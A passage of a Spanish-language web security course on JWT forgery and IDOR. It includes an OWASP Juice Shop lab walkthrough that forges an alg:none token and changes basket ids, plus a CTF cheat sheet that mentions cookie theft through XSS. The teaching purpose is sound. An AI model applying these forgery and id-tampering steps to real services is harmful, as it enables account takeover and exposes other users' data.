`header.payload.signature`, cada parte en base64url. El payload dice quién eres
(`"sub":"user"`) y va en claro: **datos firmados, no cifrados**. La firma es el
único muro.

Primero detectas, luego explotas:

- **Señal:** un token con tres partes separadas por puntos.
- **Clave débil:** crackeas el secreto y re-firmas como `admin`.
- **`alg:none`:** el servidor acepta un token sin firma.

Causa raíz: secreto débil o no fijar el algoritmo. Arreglo: secreto fuerte, fijar
el algoritmo (rechazar `alg:none`), verificar siempre la firma.

![JWT: anatomía y forja](assets/jwt-anatomia-forja.svg)

??? question "¿Cómo deduces que puedes forjar el token?"
    Decodifica el payload (es base64, se lee sin clave). Si dice tu rol o usuario y
    la seguridad depende solo de la firma, el ataque es la firma: crackear el
    secreto (clave débil) o colar `alg:none`. El payload público te dice qué
    cambiar; la firma débil te deja cambiarlo.

### 6.2 · IDOR: referencia directa sin control de acceso

`/api/user/123` → cambias a `124` y ves datos de otro, porque **nadie comprueba
que el recurso te pertenece**. Es el confused deputy: el servidor usa su autoridad
en tu nombre sin verificar la propiedad.

Primero detectas, luego explotas:

- **Señal:** identificadores predecibles en la URL o el cuerpo (secuenciales, tu nombre…).
- **Explotación:** cambias el id a uno vecino y pides.

Causa raíz: confiar en el id del cliente sin comprobar propiedad. Arreglo:
comprobar la **autorización en el servidor** (¿este recurso es tuyo?).

![IDOR: cambiar el id para ver datos ajenos](assets/idor-cambiar-id.svg)

??? question "¿Cómo confirmas un IDOR?"
    Cambia el id a uno vecino (`123` → `124`) y repite la petición. Si responde
    200 con datos de otro usuario, no hay control de acceso: IDOR confirmado. Si
    responde 403 o 404, el servidor sí comprueba la propiedad.

??? example "JWT e IDOR en Juice Shop paso a paso"
    DVWA no tiene estos módulos. El lab es **OWASP Juice Shop**, una app real con
    API REST. Levántalo como DVWA:

    ```bash
    docker run -d --name juiceshop -p 3000:3000 bkimminich/juice-shop
    ```

    Entra con el navegador de Burp a `http://localhost:3000`. Regístrate (Account
    → Login → "Not yet a customer?") y haz login.

    **Capturar el token.** En HTTP history busca `POST /rest/user/login`. La
    respuesta trae el JWT, y cada petición siguiente a la API lo reenvía:

    ```
    Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp...
    ```

    **JWT · leer.** Copia el token (sin `Bearer `) → Decoder → JWT decode:

    ```json
    { "header":  { "typ": "JWT", "alg": "RS256" },
      "payload": { "data": { "id": 1, "email": "tu@correo.test", "role": "customer" } } }
    ```

    El `role: customer` es el objetivo: volverlo `admin`. El payload es público
    (base64, no cifrado); el muro es la firma.

    **JWT · forjar.** Juice Shop firma con RS256. Dos vías clásicas, las dos con la
    extensión **JWT Editor** de Burp (Extensions → BApp Store):

    - `alg: none`: pon el algoritmo en `none` y quita la firma. Si el servidor lo
      acepta, editas el payload libremente.
    - Confusión RS256 → HS256: firmas con la **clave pública** del servidor usada
      como secreto HMAC. Si el server verifica sin fijar el algoritmo, cuela.

    Editas el payload (`role: admin` o el email que pida el reto), reenvías desde
    Repeater con el token forjado en `Authorization` y miras si el servidor lo
    toma. (`jwt_tool` hace lo mismo desde la terminal.)

    En este Juice Shop la vía `alg:none` cuela: el servidor devolvió **200** con el
    token sin firma. Para probar el rol `admin` de forma incontestable, repite
    contra un recurso solo-admin (por ejemplo `GET /rest/admin/application-configuration`).

    ![JWT forjado con alg:none, aceptado por el servidor](assets/jwt-forja-algnone.png)

    **IDOR.** No hace falta forjar nada, solo cambiar un id. Captura la petición de
    tu cesta y cambia el número:

    ```
    GET /rest/basket/1   →   GET /rest/basket/2
    ```

    Si `/2` responde 200 con la cesta de otro usuario, es IDOR: el servidor no
    comprueba que la cesta sea tuya. Mismo patrón en otros recursos con id
    secuencial. El arreglo es comprobar la propiedad del lado servidor.

    ![IDOR: /rest/basket/1 devuelve la cesta de otro usuario](assets/idor-basket.png)

    Las dos familias usan el mismo bucle que ya conoces: capturar → modificar
    (token o id) → Repeater → leer la respuesta.

## 7 · Puente a los CTFs

Método de 4 pasos para cualquier web:

1. **¿Dónde entra mi input?** Los cuatro sitios de 2.2: query string, cuerpo, headers, cookies.
2. **¿Como qué lo interpreta el otro lado?** Consulta, marcado o identidad.
3. **Detecta** con la sonda: manda algo que, si cruza, se delate.
4. **Explota** la familia confirmada.

Chuleta para el reto:

| Ataque | Se interpreta como | Sonda | Dónde se explota |
|---|---|---|---|
| **SQLi** | consulta a la BD | comilla `'` | login bypass, UNION |
| **XSS** | HTML / JS | marcador (`<b>`, texto único) | robar la cookie |
| **JWT** | identidad firmada | token de 3 partes | re-firmar (clave débil, `alg:none`) |
| **IDOR** | permiso sobre un recurso | id predecible | cambiar el id |

- CTF1 (Easy) y CTF2 (intermedio) son estas familias **encadenadas** en una app real.
- Antes de los retos, pasa por los **[mini-labs](mini-labs.md)**: una práctica corta por familia.
